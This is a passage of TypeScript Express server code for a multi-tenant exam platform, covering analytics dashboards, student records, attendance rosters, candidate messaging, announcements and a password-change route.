  const confirmedRegs = d.registrations.filter((r) => r.approval === "confirmed" && r.tenantId === tenantId);
  const completionRate = confirmedRegs.length ? Math.round((confirmedRegs.filter((r) => r.status === "submitted").length / confirmedRegs.length) * 100) : 0;

  const liveAttempts = d.attempts.filter((a) => a.status === "in_progress" && a.tenantId === tenantId);
  const recentForIntegrity = [...submitted].sort((a, b) => newestFirst(a.submittedAt, b.submittedAt)).slice(0, 300);
  const integrityEvMap = await proctorStore.forAttempts([...recentForIntegrity.map((a) => a.id), ...liveAttempts.map((a) => a.id)]);
  const cheatingDetected = [...integrityEvMap.values()].filter((evs) => evs.some((e) => e.severity !== "info")).length;
  const integrityDenom = recentForIntegrity.length + liveAttempts.length;
  const integrityScore = integrityDenom ? Math.max(0, Math.round((1 - cheatingDetected / integrityDenom) * 100)) : 100;

  const cards = {
    avgScore, avgScoreDelta: delta(avgScore, avgScoreLast),
    totalExams: submitted.length, totalExamsDelta: delta(thisMonth.length, lastMonth.length ? lastMonth.length : null),
    passRate: passRate ?? 0, passRateDelta: passRate !== null ? delta(passRate, passRateLast) : null,
    completionRate,
    integrityScore,
    highest, lowest, avgMin, top,
  };

  // ---- Row 2A: per-subject score trend over the last 6 months (top 4 subjects by volume) ----
  const months6: { key: string; label: string }[] = [];
  for (let i = 5; i >= 0; i--) { const x = new Date(nowD.getFullYear(), nowD.getMonth() - i, 1); months6.push({ key: `${x.getFullYear()}-${x.getMonth()}`, label: x.toLocaleString(undefined, { month: "short" }) }); }
  const subjectVolume = new Map<string, number>();
  for (const a of submitted) subjectVolume.set(subjectOf(a.examId), (subjectVolume.get(subjectOf(a.examId)) ?? 0) + 1);
  const topSubjects = [...subjectVolume.entries()].sort((a, b) => b[1] - a[1]).slice(0, 4).map(([s]) => s);
  const subjectTrend = months6.map((m) => {
    const row: Record<string, string | number | null> = { month: m.label };
    for (const subj of topSubjects) {
      const ax = submitted.filter((a) => subjectOf(a.examId) === subj && a.submittedAt && monthKey(a.submittedAt) === m.key);
      row[subj] = ax.length ? avg(ax.map((a) => a.score ?? 0)) : null;
    }
    return row;
  });

  // ---- Row 2B: subject performance bars (avg score by real subject, top 6) ----
  const subjectBars = [...subjectVolume.keys()].map((subj) => {
    const ax = submitted.filter((a) => subjectOf(a.examId) === subj);
    return { subject: subj, avgScore: avg(ax.map((a) => a.score ?? 0)), attempts: ax.length };
  }).sort((a, b) => b.attempts - a.attempts).slice(0, 6);

  // ---- Row 2C: question-type accuracy (institution-wide, top 4 types by volume) ----
  const recentForQ = [...submitted].sort((a, b) => newestFirst(a.submittedAt, b.submittedAt)).slice(0, 300);
  const ansMap = await answerStore.forAttempts(recentForQ.map((a) => a.id));
  const typeStat = new Map<string, { c: number; t: number }>();
  const recentIds = new Set(recentForQ.map((a) => a.id));
  for (const [attemptId, arr] of ansMap) {
    if (!recentIds.has(attemptId)) continue;
    for (const an of arr) {
      const q = questionsById.get(an.questionId);
      if (!q) continue;
      const st = typeStat.get(q.type) ?? { c: 0, t: 0 };
      st.t++; if (an.correct === true) st.c++;
      typeStat.set(q.type, st);
    }
  }
  const QUESTION_TYPE_LABEL: Record<string, string> = { mcq: "Multiple Choice", true_false: "True / False", short: "Short Answer", numeric: "Numeric", essay: "Essay", code: "Code", matching: "Matching", ordering: "Ordering", cloze: "Cloze", hotspot: "Hotspot", file_upload: "File Upload", parameterized: "Parameterized", media_comprehension: "Media Comprehension" };
  const questionTypeAnalysis = [...typeStat.entries()]
    .map(([type, st]) => ({ type: QUESTION_TYPE_LABEL[type] ?? type, score: st.t ? Math.round((st.c / st.t) * 100) : 0, volume: st.t }))
    .sort((a, b) => b.volume - a.volume).slice(0, 4);

  // ---- Score Distribution: real submitted-score histogram, tenant-configurable
  // band edges (Settings → Exam Defaults), defaulting to the spec's 5-band
  // scheme. The final band's ceiling (100%) is always implicit. ----
  const bandEdges = tenantId ? (getOrgSettings(tenantId).scoreBandEdges ?? [20, 40, 60, 80]) : [20, 40, 60, 80];
  const scoreDistribution = (() => {
    const edges = [0, ...bandEdges, 100];
    const total = scores.length || 1;
    const bands = [];
    for (let i = 0; i < edges.length - 1; i++) {
      const lo = i === 0 ? 0 : edges[i] + 1;
      const hi = edges[i + 1];
      const count = scores.filter((s) => s >= lo && s <= hi).length;
      bands.push({ label: `${lo}–${hi}%`, count, pct: Math.round((count / total) * 100) });
    }
    return bands;
  })();

  // ---- Demographic Analysis: real average score + pass rate grouped by
  // gender and by department — the only two demographic dimensions this app
  // actually has data for today (see the Learning Structure notes: students
  // aren't linked to Program/Campus with any real usage yet, and there's no
  // age-group/category concept, so those stay out rather than being faked). ----
  const demoGroup = (keyOf: (u: User) => string | null) => {
    const buckets = new Map<string, Attempt[]>();
    for (const a of submitted) {
      const student = usersById.get(a.candidateId);
      const key = student ? keyOf(student) : null;
      if (!key) continue;
      (buckets.get(key) ?? buckets.set(key, []).get(key)!).push(a);
    }
    return [...buckets.entries()]
      .map(([label, ax]) => ({ label, count: ax.length, avgScore: avg(ax.map((a) => a.score ?? 0)), passRate: passRateOf(ax) ?? 0 }))
      .sort((a, b) => b.count - a.count);
  };
  const demographics = {
    byGender: demoGroup((u) => u.gender ?? null),
    byDepartment: demoGroup((u) => (u.departmentId ? (departmentsById.get(u.departmentId)?.name ?? null) : null)),
  };

  // ---- Row 3A: question difficulty tiers (real correctness-rate bands, institution-wide) ----
  const qStat = new Map<string, { c: number; t: number }>();
  for (const arr of ansMap.values()) for (const an of arr) { const st = qStat.get(an.questionId) ?? { c: 0, t: 0 }; st.t++; if (an.correct === true) st.c++; qStat.set(an.questionId, st); }
  const rates = [...qStat.values()].filter((s) => s.t > 0).map((s) => s.c / s.t);
  const totalQ = rates.length || 1;
  const bucket = (arr: number[]) => ({ share: Math.round((arr.length / totalQ) * 100), correct: arr.length ? Math.round((arr.reduce((p, c) => p + c, 0) / arr.length) * 100) : 0 });
  const questionDifficulty = [
    { tier: "Easy to answer", ...bucket(rates.filter((r) => r >= 0.7)) },
    { tier: "Moderate", ...bucket(rates.filter((r) => r >= 0.4 && r < 0.7)) },
    { tier: "Hard to answer", ...bucket(rates.filter((r) => r < 0.4)) },
  ];

  // ---- Row 3B: accuracy donut + real completion-pace buckets (time used ÷ allotted time) ----
  const totalAnswered = [...qStat.values()].reduce((s, v) => s + v.t, 0);
  const totalCorrect = [...qStat.values()].reduce((s, v) => s + v.c, 0);
  const accuracy = totalAnswered ? Math.round((totalCorrect / totalAnswered) * 100) : 0;
  const paceBuckets = { fast: 0, normal: 0, slow: 0 };
  for (const a of submitted) {
    if (!a.submittedAt) continue;
    const exam = examById(a.examId);
    const allotted = exam?.durationMinutes ?? a.durationMinutes;
    if (!allotted) continue;
    const takenMin = (new Date(a.submittedAt).getTime() - new Date(a.startedAt).getTime()) / 60000;
    const ratio = takenMin / allotted;
    if (ratio < 0.5) paceBuckets.fast++; else if (ratio <= 0.9) paceBuckets.normal++; else paceBuckets.slow++;
  }

  // ---- Row 3C: weekly attempt activity (real submission counts, last 6 weeks) ----
  // Each submission time is read once and dropped into its week, instead of re-reading every attempt's date for each of the 6 weeks.
  const weekCounts = new Array<number>(6).fill(0);
  const weekMs = 7 * 86_400_000;
  for (const a of submitted) {
    if (!a.submittedAt) continue;
    const ago = nowD.getTime() - new Date(a.submittedAt).getTime(); // how long ago it was submitted
    if (ago < 0 || ago >= 6 * weekMs) continue;                      // in the future, or older than 6 weeks
    weekCounts[5 - Math.floor(ago / weekMs)]++;                     // week windows are (end - 7 days, end], oldest first
  }
  const weeklyActivity: { week: string; attempts: number }[] = weekCounts.map((attempts, i) => ({ week: `Wk ${i + 1}`, attempts }));

  // ---- Row 4A: monthly average-score trend (real, last 6 months) ----
  const monthlyPerformance = months6.map((m) => {
    const ax = submitted.filter((a) => a.submittedAt && monthKey(a.submittedAt) === m.key);
    return { month: m.label, score: ax.length ? avg(ax.map((a) => a.score ?? 0)) : null };
  });

  const payload = {
    cards, subjectTrend, topSubjects, subjectBars, questionTypeAnalysis, questionDifficulty,
    accuracy, paceBuckets, weeklyActivity, monthlyPerformance, scoreDistribution, demographics,
  };
  analyticsCache.set(tenantId ?? "", payload);
  res.json(payload);
});

// ---- admin: certificates ----
app.get("/api/admin/certificates", requirePermission("results.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const usersById = new Map(db.data!.users.map((u) => [u.id, u]));
  const examsById = new Map(db.data!.exams.map((e) => [e.id, e]));
  const certificates = db.data!.certificates
    .filter((c) => c.tenantId === tenantId)
    .map((c) => ({
      certNumber: c.certNumber,
      score: c.score,
      issuedAt: c.issuedAt,
      examTitle: examsById.get(c.examId)?.title ?? "Examination",
      candidateName: usersById.get(c.candidateId)?.name ?? "Candidate",
    }))
    .sort((a, b) => newestFirst(a.issuedAt, b.issuedAt));
  res.json({ certificates });
});

// ---- admin: registrations (one row per candidate↔exam enrolment) ----
app.get("/api/admin/registrations", requirePermission("students.manage"), (req, res) => {
  const tenantId = currentTenantId(req);
  const candidateIds = new Set(db.data!.users.filter((u) => u.role === "candidate" && u.tenantId === tenantId).map((u) => u.id));
  // Looked up by id, not searched for again for every registration (with thousands of each, that took seconds).
  const examsById = new Map(db.data!.exams.map((e) => [e.id, e]));
  const usersById = new Map(db.data!.users.map((u) => [u.id, u]));
  const attemptsOf = groupBy(db.data!.attempts, (a) => a.registrationId);
  const rows = db.data!.registrations
    .filter((r) => r.tenantId === tenantId && candidateIds.has(r.candidateId))
    .map((r) => {
    const exam = examsById.get(r.examId);
    const cand = usersById.get(r.candidateId);
    const attempt = [...(attemptsOf.get(r.id) ?? [])]
      .sort((a, b) => newestFirst(a.startedAt, b.startedAt))[0] ?? null;
    return {
      id: r.id,
      examTitle: exam?.title ?? "Examination",
      examCode: exam?.code ?? "",
      candidateId: r.candidateId,
      candidateName: cand?.name ?? "Candidate",
      candidateEmail: cand?.email ?? "",
      status: r.status,
      approval: r.approval,
      scheduled: r.scheduledStart ?? exam?.availableFrom ?? null,
      systemCheckPassed: r.systemCheckPassed,
      identity: r.studentRef ?? null,
      score: attempt?.status === "submitted" ? attempt.score : null,
      passed: attempt?.passed ?? null,
      attemptId: attempt?.id ?? null,
      registeredAt: r.createdAt ?? null,
    };
  }).sort((a, b) => (b.registeredAt ?? "").localeCompare(a.registeredAt ?? ""));

  const totals = {
    total: rows.length,
    confirmed: rows.filter((r) => r.approval === "confirmed" && r.status !== "submitted").length,
    pending: rows.filter((r) => r.approval === "pending" && r.status !== "submitted").length,
    completed: rows.filter((r) => r.status === "submitted").length,
  };
  res.json({ totals, registrations: rows });
});

app.patch("/api/admin/registrations/:id/status", requirePermission("students.manage"), async (req, res) => {
  const reg = db.data!.registrations.find((r) => r.id === req.params.id && r.tenantId === currentTenantId(req));
  if (!reg) return res.status(404).json({ error: "Registration not found." });
  const approval = req.body?.approval;
  let justConfirmed = false;
  if (approval !== undefined) {
    if (!["pending", "confirmed", "rejected"].includes(approval)) {
      return res.status(400).json({ error: "Invalid status." });
    }
    justConfirmed = approval === "confirmed" && reg.approval !== "confirmed";
    reg.approval = approval;
  }
  // Optional reschedule: ISO datetime, or null to clear the window.
  if ("scheduledStart" in (req.body ?? {})) {
    reg.scheduledStart = req.body.scheduledStart ? String(req.body.scheduledStart) : null;
  }
  await db.upsert("registrations", reg);
  if (justConfirmed) void notifyRegistered(reg);
  res.json({ ok: true, registration: reg });
});

// ---- admin: candidate directory ----
app.get("/api/admin/candidate-stats", requirePermission("students.manage"), (req, res) => {
  const tenantId = currentTenantId(req);
  // Grouped once up front: looking each student's rows up in a list of thousands, student after student, kept the server busy for
  // a quarter of a second on a big school.
  const attemptsOf = groupBy(db.data!.attempts.filter((a) => a.status === "submitted"), (a) => a.candidateId);
  const registrationsOf = groupBy(db.data!.registrations, (r) => r.candidateId);
  const certificatesOf = groupBy(db.data!.certificates, (c) => c.candidateId);
  const candidates = db.data!.users
    .filter((u) => u.role === "candidate" && u.tenantId === tenantId)
    .map((u) => {
      const myAttempts = attemptsOf.get(u.id) ?? [];
      const scores = myAttempts.map((a) => a.score ?? 0);
      const last = myAttempts.map((a) => a.submittedAt).filter(Boolean).sort().pop() ?? null;
      return {
        id: u.id,
        name: u.name,
        email: u.email,
        registered: registrationsOf.get(u.id)?.length ?? 0,
        submitted: myAttempts.length,
        avgScore: scores.length ? Math.round(scores.reduce((p, c) => p + c, 0) / scores.length) : 0,
        certificates: certificatesOf.get(u.id)?.length ?? 0,
        lastActivity: last,
      };
    });
  res.json({ candidates });
});

// ---- admin: Students (SIS) — student-centric records ----
// One row per student, aggregating their whole record (vs. registrations = per-exam rows).
app.get("/api/admin/students", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const evMap = await proctorStore.forAttempts(db.data!.attempts.filter((a) => a.status === "submitted" && a.tenantId === tenantId).map((a) => a.id));
  // Grouped / indexed once up front instead of searching the whole tables again for every student (see group.ts).
  const registrationsOf = groupBy(db.data!.registrations, (r) => r.candidateId);
  const submittedOf = groupBy(db.data!.attempts.filter((a) => a.status === "submitted"), (a) => a.candidateId);
  const certificatesOf = groupBy(db.data!.certificates, (c) => c.candidateId);
  const examsById = new Map(db.data!.exams.map((e) => [e.id, e]));
  const departmentsById = new Map(db.data!.departments.map((d) => [d.id, d]));
  const programsById = new Map(db.data!.programs.map((p) => [p.id, p]));
  const students = db.data!.users
    .filter((u) => u.role === "candidate" && u.tenantId === tenantId)
    .map((u) => {
      const regs = registrationsOf.get(u.id) ?? [];
      const attempts = submittedOf.get(u.id) ?? [];
      const scores = attempts.map((a) => a.score ?? 0);
      const integrities = attempts.map((a) => scoreOf(cleanEvents(evMap.get(a.id) ?? [], a.submittedAt)));
      const last = attempts.map((a) => a.submittedAt).filter(Boolean).sort().pop() ?? null;
      const missingDays = regs.filter((r) => attendanceFor(r, examsById.get(r.examId)) === "absent").length;
      return {
        id: u.id,
        name: u.name,
        email: u.email,
        gender: u.gender ?? null,
        age: u.age ?? null,
        studentClass: u.studentClass ?? null,
        phone: u.phone ? (decryptString(u.phone) ?? null) : null,
        departmentId: u.departmentId ?? null,
        departmentName: u.departmentId ? (departmentsById.get(u.departmentId)?.name ?? null) : null,
        programId: u.programId ?? null,
        programName: u.programId ? (programsById.get(u.programId)?.name ?? null) : null,
        enrollments: regs.length,
        confirmed: regs.filter((r) => r.approval === "confirmed").length,
        completed: attempts.length,
        avgScore: scores.length ? Math.round(scores.reduce((p, c) => p + c, 0) / scores.length) : null,
        avgIntegrity: integrities.length ? Math.round(integrities.reduce((p, c) => p + c, 0) / integrities.length) : null,
        certificates: certificatesOf.get(u.id)?.length ?? 0,
        missingDays,
        lastActivity: last,
      };
    })
    .sort((a, b) => a.name.localeCompare(b.name));

  const totalScores = students.flatMap((s) => (s.avgScore !== null ? [s.avgScore] : []));
  const classes = db.data!.classes
    .filter((c) => c.tenantId === tenantId)
    .sort((a, b) => a.name.localeCompare(b.name))
    .map((c) => ({ id: c.id, name: c.name, code: c.code ?? "", memberIds: c.memberIds }));
  res.json({
    students,
    classes,
    totals: {
      students: students.length,
      completed: students.reduce((s, x) => s + x.completed, 0),
      certificates: students.reduce((s, x) => s + x.certificates, 0),
      avgScore: totalScores.length ? Math.round(totalScores.reduce((p, c) => p + c, 0) / totalScores.length) : null,
    },
  });
});

app.patch("/api/admin/students/:id", requirePermission("students.manage"), async (req, res) => {
  const u = db.data!.users.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req) && x.role === "candidate");
  if (!u) return res.status(404).json({ error: "Student not found." });
  const b = req.body ?? {};
  if (typeof b.name === "string" && b.name.trim()) u.name = b.name.trim();
  if (typeof b.email === "string" && b.email.trim()) {
    const taken = db.data!.users.find((x) => x.id !== u.id && x.email.toLowerCase() === b.email.trim().toLowerCase());
    if (taken) return res.status(409).json({ error: "Another account already uses that email." });
    u.email = b.email.trim();
  }
  if (typeof b.gender === "string") u.gender = b.gender;
  if ("age" in b) u.age = b.age === null || b.age === "" ? undefined : Number(b.age);
  const previousClass = u.studentClass;
  if (typeof b.studentClass === "string") u.studentClass = b.studentClass.trim();
  if (typeof b.phone === "string") u.phone = b.phone.trim() ? encryptString(b.phone.trim()) : undefined;
  if ("departmentId" in b) {
    u.departmentId = b.departmentId && db.data!.departments.some((d) => d.id === b.departmentId && d.tenantId === u.tenantId) ? b.departmentId : null;
  }
  if ("programId" in b) {
    u.programId = b.programId && db.data!.programs.some((p) => p.id === b.programId && p.tenantId === u.tenantId) ? b.programId : null;
  }
  await db.upsert("users", u);
  if (typeof b.studentClass === "string") {
    // Their class on the profile changed: they leave the class of the old name (exam sign-ups stay) and join the new one,
    // which is made if the school has none by that name.
    if (classKey(previousClass ?? "") !== classKey(u.studentClass ?? "")) {
      const left = removeFromClassNamed(db.data!.classes, u.tenantId, previousClass, u.id);
      if (left) await db.upsert("classes", left);
    }
    await autoPlaceInClasses(u.tenantId, [u]);
  }
  await recordAudit(req, "student.updated", `${u.name} <${u.email}>`);
  res.json({ ok: true });
});

app.get("/api/admin/students/:id", requirePermission("students.manage"), async (req, res) => {
  const u = db.data!.users.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req) && x.role === "candidate");
  if (!u) return res.status(404).json({ error: "Student not found." });
  const examOf = (id: string) => db.data!.exams.find((e) => e.id === id);
  const evMap = await proctorStore.forAttempts(db.data!.attempts.filter((a) => a.candidateId === u.id && a.status === "submitted").map((a) => a.id));

  const enrollments = db.data!.registrations
    .filter((r) => r.candidateId === u.id)
    .map((r) => {
      const exam = examOf(r.examId);
      return {
        regId: r.id,
        examTitle: exam?.title ?? "Examination",
        examCode: exam?.code ?? "",
        status: r.status,
        approval: r.approval,
        scheduled: r.scheduledStart ?? exam?.availableFrom ?? null,
        checkedIn: r.systemCheckPassed,
        identity: r.studentRef ?? null,
        registeredAt: r.createdAt ?? null,
      };
    })
    .sort((a, b) => (b.registeredAt ?? "").localeCompare(a.registeredAt ?? ""));

  const attempts = db.data!.attempts
    .filter((a) => a.candidateId === u.id && a.status === "submitted")
    .map((a) => {
      const exam = examOf(a.examId);
      const cert = db.data!.certificates.find((c) => c.attemptId === a.id);
      return {
        attemptId: a.id,
        examTitle: exam?.title ?? "Examination",
        examCode: exam?.code ?? "",
        score: a.score ?? 0,
        passed: a.passed ?? false,
        gradingStatus: a.gradingStatus ?? "auto_graded",
        submittedAt: a.submittedAt,
        integrity: scoreOf(cleanEvents(evMap.get(a.id) ?? [], a.submittedAt)),
        certNumber: cert?.certNumber ?? null,
      };
    })
    .sort((a, b) => (b.submittedAt ?? "").localeCompare(a.submittedAt ?? ""));

  const certificates = db.data!.certificates
    .filter((c) => c.candidateId === u.id)
    .map((c) => ({ certNumber: c.certNumber, examTitle: examOf(c.examId)?.title ?? "Examination", score: c.score, issuedAt: c.issuedAt }))
    .sort((a, b) => b.issuedAt.localeCompare(a.issuedAt));

  const scores = attempts.map((a) => a.score);
  const integrities = attempts.map((a) => a.integrity);
  res.json({
    student: { id: u.id, name: u.name, email: u.email, accommodationsExtraMinutes: u.accommodationsExtraMinutes ?? 0 },
    aiEnabled: aiEnabled(),
    stats: {
      enrollments: enrollments.length,
      completed: attempts.length,
      avgScore: scores.length ? Math.round(scores.reduce((p, c) => p + c, 0) / scores.length) : null,
      passRate: attempts.length ? Math.round((attempts.filter((a) => a.passed).length / attempts.length) * 100) : null,
      avgIntegrity: integrities.length ? Math.round(integrities.reduce((p, c) => p + c, 0) / integrities.length) : null,
      certificates: certificates.length,
      gpa: cumulativeGpa(scores),
    },
    enrollments,
    attempts,
    certificates,
    trend: buildStudentTrend(u.id),
  });
});

// ---- admin: Attendance — per-exam session roster ----
type AttendanceStatus = "completed" | "in_progress" | "present" | "absent" | "expected" | "not_confirmed";

/** Derive a candidate's attendance for one exam from their registration + attempt. */
function attendanceFor(reg: Registration, exam: Exam | undefined): AttendanceStatus {
  if (reg.approval !== "confirmed") return "not_confirmed";
  if (reg.status === "submitted") return "completed";
  if (reg.status === "in_progress") return "in_progress";
  if (reg.status === "checked_in" || reg.systemCheckPassed || reg.checkedInAt) return "present";
  // Not checked in: absent only once the scheduled window has clearly passed.
  const scheduled = reg.scheduledStart ?? exam?.availableFrom ?? null;
  if (scheduled) {
    const endMs = new Date(scheduled).getTime() + (exam?.durationMinutes ?? 0) * 60_000;
    if (Date.now() > endMs) return "absent";
  }
  return "expected";
}

app.get("/api/admin/attendance", requirePermission("students.manage"), (req, res) => {
  const tenantId = currentTenantId(req);
  const candidateIds = new Set(db.data!.users.filter((u) => u.role === "candidate" && u.tenantId === tenantId).map((u) => u.id));
  const sessions = db.data!.exams
    .filter((exam) => exam.tenantId === tenantId)
    .map((exam) => {
      const regs = db.data!.registrations.filter((r) => r.examId === exam.id && candidateIds.has(r.candidateId));
      const statuses = regs.map((r) => attendanceFor(r, exam));
      const confirmed = statuses.filter((s) => s !== "not_confirmed").length;
      const present = statuses.filter((s) => s === "present" || s === "in_progress" || s === "completed").length;
      return {
        examId: exam.id,
        title: exam.title,
        code: exam.code,
        status: exam.status,
        scheduled: exam.availableFrom ?? null,
        enrolled: regs.length,
        confirmed,
        present,
        completed: statuses.filter((s) => s === "completed").length,
        inProgress: statuses.filter((s) => s === "in_progress").length,
        absent: statuses.filter((s) => s === "absent").length,
      };
    })
    .sort((a, b) => b.enrolled - a.enrolled || a.title.localeCompare(b.title));
  res.json({ sessions });
});

app.get("/api/admin/attendance/:examId", requirePermission("students.manage"), (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.examId && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const roster = db.data!.registrations
    .filter((r) => r.examId === exam.id)
    .map((r) => {
      const u = db.data!.users.find((x) => x.id === r.candidateId);
      if (!u || u.role !== "candidate") return null;
      const attempt = db.data!.attempts
        .filter((a) => a.registrationId === r.id)
        .sort((a, b) => b.startedAt.localeCompare(a.startedAt))[0] ?? null;
      return {
        candidateId: u.id,
        name: u.name,
        email: u.email,
        status: attendanceFor(r, exam),
        approval: r.approval,
        scheduled: r.scheduledStart ?? exam.availableFrom ?? null,
        checkedInAt: r.checkedInAt ?? null,
        startedAt: attempt?.startedAt ?? null,
        submittedAt: attempt?.submittedAt ?? null,
        identity: r.studentRef ?? null,
        hasPhoto: !!r.verificationPhoto,
        rulesAccepted: !!r.rulesAcceptedAt,
        attemptId: attempt?.id ?? null,
      };
    })
    .filter(Boolean)
    .sort((a, b) => (a!.name).localeCompare(b!.name));

  const statuses = (roster as NonNullable<(typeof roster)[number]>[]).map((r) => r.status);
  res.json({
    exam: { id: exam.id, title: exam.title, code: exam.code, durationMinutes: exam.durationMinutes, scheduled: exam.availableFrom ?? null },
    summary: {
      enrolled: roster.length,
      present: statuses.filter((s) => s === "present" || s === "in_progress" || s === "completed").length,
      inProgress: statuses.filter((s) => s === "in_progress").length,
      completed: statuses.filter((s) => s === "completed").length,
      absent: statuses.filter((s) => s === "absent").length,
    },
    roster,
  });
});

// ---- admin: Communication — send messages to candidates (recorded to the mock outbox) ----
// Batch 2 of the permission migration (see test/permissions.test.ts): send/view_log
// map exactly onto today's GRADERS gate, and the new communication.manage key
// (admin-only by default) covers the three actions that were requireRole("admin")
// alone — deleting announcements and sending test emails/SMS.
app.post("/api/admin/communication/send", requirePermission("communication.send"), async (req, res) => {
  const { audience, examId, candidateIds, subject, body } = req.body ?? {};
  if (!subject || !body) return res.status(400).json({ error: "Subject and body are required." });

  const tenantId = currentTenantId(req);
  const candidates = db.data!.users.filter((u) => u.tenantId === tenantId && u.role === "candidate");
  let recipients: typeof candidates = [];
  if (audience === "exam" && examId) {
    const ids = new Set(db.data!.registrations.filter((r) => r.examId === examId).map((r) => r.candidateId));
    recipients = candidates.filter((u) => ids.has(u.id));
  } else if (audience === "selected" && Array.isArray(candidateIds)) {
    const ids = new Set(candidateIds.map(String));
    recipients = candidates.filter((u) => ids.has(u.id));
  } else {
    recipients = candidates; // "all"
  }
  if (recipients.length === 0) return res.status(400).json({ error: "No recipients matched." });

  // Personalise simple {{name}} / {{email}} placeholders per recipient, then send.
  let delivered = 0, failed = 0;
  // A few at a time rather than one after another (see mapLimit).
  await mapLimit(recipients, 5, async (u) => {
    const subj = String(subject).replace(/\{\{name\}\}/g, u.name).replace(/\{\{email\}\}/g, u.email);
    const text = String(body).replace(/\{\{name\}\}/g, u.name).replace(/\{\{email\}\}/g, u.email);
    const r = await sendMail(u.email, subj, text, undefined, tenantId ?? undefined);
    if (r.delivery === "sent") delivered++;
    else if (r.delivery === "failed") failed++;
  });
  res.json({ ok: true, sent: recipients.length, delivered, failed, mailer: mailerStatus() });
});

app.get("/api/admin/communication/status", requirePermission("communication.view_log"), (_req, res) => {
  res.json(mailerStatus());
});
app.post("/api/admin/communication/test", requirePermission("communication.manage"), async (req, res) => {
  const to = String(req.body?.to ?? "").trim();
  if (!to) return res.status(400).json({ error: "Provide an email address to test." });
  const r = await sendMail(to, "Oriole email test", "This is a test email from Oriole — your SMTP configuration is working.", undefined, currentTenantId(req) ?? undefined);
  await recordAudit(req, "email.test", to);
  res.json({ ...r, status: mailerStatus() });
});

// ---- admin: SMS / WhatsApp reminders ----
app.get("/api/admin/sms/status", requirePermission("communication.view_log"), (_req, res) => {
  res.json({ ...smsStatus(), recent: recentSms(50) });
});
app.post("/api/admin/sms/test", requirePermission("communication.manage"), async (req, res) => {
  const to = String(req.body?.to ?? "").trim();
  if (!to) return res.status(400).json({ error: "Provide a phone number to test." });
  const r = await sendSms(to, "Test message from Oriole — your SMS reminders are working.");
  await recordAudit(req, "sms.test", to);
  res.json({ ...r, status: smsStatus() });
});

// ---- admin: Announcements ----
function audienceUsers(audience: string, tenantId: string | null) {
  const users = db.data!.users.filter((u) => u.tenantId === tenantId);
  if (audience === "students") return users.filter((u) => u.role === "candidate");
  if (audience === "admins") return users.filter((u) => u.role === "admin");
  if (audience === "instructors") return []; // no instructor role yet
  return users; // everyone
}

app.get("/api/admin/announcements", requirePermission("communication.view_log"), (req, res) => {
  const tenantId = currentTenantId(req);
  const announcements = db.data!.announcements.filter((a) => a.tenantId === tenantId).sort((a, b) => b.createdAt.localeCompare(a.createdAt));
  res.json({
    announcements,
    kpis: {
      total: announcements.length,
      sent: announcements.filter((a) => a.status === "sent").length,
      scheduled: announcements.filter((a) => a.status === "scheduled").length,
      drafts: announcements.filter((a) => a.status === "draft").length,
    },
  });
});

app.post("/api/admin/announcements", requirePermission("communication.send"), async (req, res) => {
  const user = currentUser(req)!;
  const tenantId = currentTenantId(req);
  const { title, message, audience, priority, channels, scheduledFor, draft, pinned, department } = req.body ?? {};
  if (!title?.trim() || !message?.trim()) return res.status(400).json({ error: "Title and message are required." });

  const validChannels = ["in_app", "email", "sms", "whatsapp"];
  const chans: string[] = Array.isArray(channels) ? channels.filter((c) => validChannels.includes(c)) : ["in_app"];
  if (chans.length === 0) chans.push("in_app");
  const aud = ["everyone", "students", "instructors", "admins"].includes(audience) ? audience : "students";

  let status: "draft" | "scheduled" | "sent" = "sent";
  if (draft) status = "draft";
  else if (scheduledFor && new Date(scheduledFor).getTime() > Date.now()) status = "scheduled";

  // The email channel delivers immediately on send via the configured mailer.
  let emailedCount = 0;
  if (status === "sent" && chans.includes("email")) {
    // A few at a time rather than one after another: with hundreds of students, one by one made this click take minutes.
    const recipients = audienceUsers(aud, tenantId).filter((u) => u.email);
    await mapLimit(recipients, 5, async (u) => {
      await sendMail(u.email, `[Announcement] ${title}`, message, undefined, tenantId ?? undefined);
      emailedCount++;
    });
  }

  const ann = {
    id: nanoid(12),
    tenantId: tenantId ?? undefined,
    title: String(title).trim(),
    message: String(message).trim(),
    audience: aud as "everyone" | "students" | "instructors" | "admins",
    priority: (["normal", "high", "urgent"].includes(priority) ? priority : "normal") as "normal" | "high" | "urgent",
    channels: chans as ("in_app" | "email" | "sms" | "whatsapp")[],
    status,
    scheduledFor: scheduledFor || null,
    createdAt: now(),
    sentAt: status === "sent" ? now() : null,
    emailedCount,
    createdBy: user.id,
    pinned: !!pinned,
    department: typeof department === "string" ? department.trim().slice(0, 80) : undefined,
  };
  db.data!.announcements.push(ann);
  await db.upsert("announcements", ann);
  await recordAudit(req, "announcement.created", `${ann.title} → ${ann.audience} (${ann.status})`);
  res.json({ announcement: ann, emailedCount });
});

app.delete("/api/admin/announcements/:id", requirePermission("communication.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const ann = db.data!.announcements.find((a) => a.id === req.params.id && a.tenantId === tenantId);
  if (!ann) return res.status(404).json({ error: "Not found." });
  db.data!.announcements = db.data!.announcements.filter((a) => a.id !== ann.id);
  await db.remove("announcements", ann.id);
  res.json({ ok: true });
});

// ---------------------------------------------------------------- STUDENT PORTAL (self-service)
app.post("/api/me/password", requireAuth, validate(passwordChangeSchema), async (req, res) => {
  const user = currentUser(req)!;
  // Candidates can't change their own password at all — it's administrator-managed
  // (prevents account hand-off and keeps identity stable for proctoring).
  if (user.role === "candidate") return res.status(403).json({ error: "Password changes are managed by your administrator." });
  // Staff can't change their password mid-exam either (defensive; staff rarely sit exams).
  const activeAttempt = db.data!.attempts.find((a) => a.candidateId === user.id && a.status === "in_progress");
  if (activeAttempt) return res.status(409).json({ error: "You can't change your password while an exam is in progress." });
  const { current, password } = req.body ?? {};
  if (!password || String(password).length < 12) return res.status(400).json({ error: "New password must be at least 12 characters." });
  if (!current || !(await bcrypt.compare(String(current), user.passwordHash))) return res.status(400).json({ error: "Current password is incorrect." });
  user.passwordHash = await bcrypt.hash(String(password), BCRYPT_COST);
  user.tokenVersion = (user.tokenVersion ?? 0) + 1; // revoke other sessions on password change
  await db.upsert("users", user);
  await issueSession(req, res, user); // keep the caller signed in with a token at the new version
  res.json({ ok: true });
